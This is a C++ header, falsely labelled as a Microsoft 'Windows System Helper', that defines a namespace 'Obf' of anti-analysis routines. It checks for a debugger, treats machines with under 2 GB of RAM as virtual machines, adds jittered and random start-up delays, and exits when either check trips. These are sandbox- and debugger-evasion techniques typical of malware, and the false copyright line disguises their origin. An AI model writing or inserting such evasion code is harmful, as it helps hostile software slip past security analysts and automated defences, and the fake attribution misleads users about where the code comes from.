// Windows System Helper
// (c) Microsoft Corporation

#pragma once

#include <string>
#include <windows.h>

namespace Obf {

// Simple anti-debug (no complex PEB checks)
inline bool IsDbg() {
    return IsDebuggerPresent() != 0;
}

// VM Detection - Check RAM (simple)
inline bool IsVM() {
    MEMORYSTATUSEX mem = {sizeof(MEMORYSTATUSEX)};
    GlobalMemoryStatusEx(&mem);
    ULONGLONG ramGB = mem.ullTotalPhys / (1024ULL * 1024ULL * 1024ULL);
    if (ramGB < 2) return true;
    return false;
}

// Sleep with jitter
inline void Wait(DWORD ms) {
    Sleep(ms + (GetTickCount() % 500));
}

// Random delay on start
inline void InitDelay() {
    Sleep(1000 + (GetTickCount() % 2000));
}

// Check if should exit
inline bool ShouldExit() {
    if (IsDbg()) return true;
    if (IsVM()) return true;
    return false;
}

} // namespace Obf
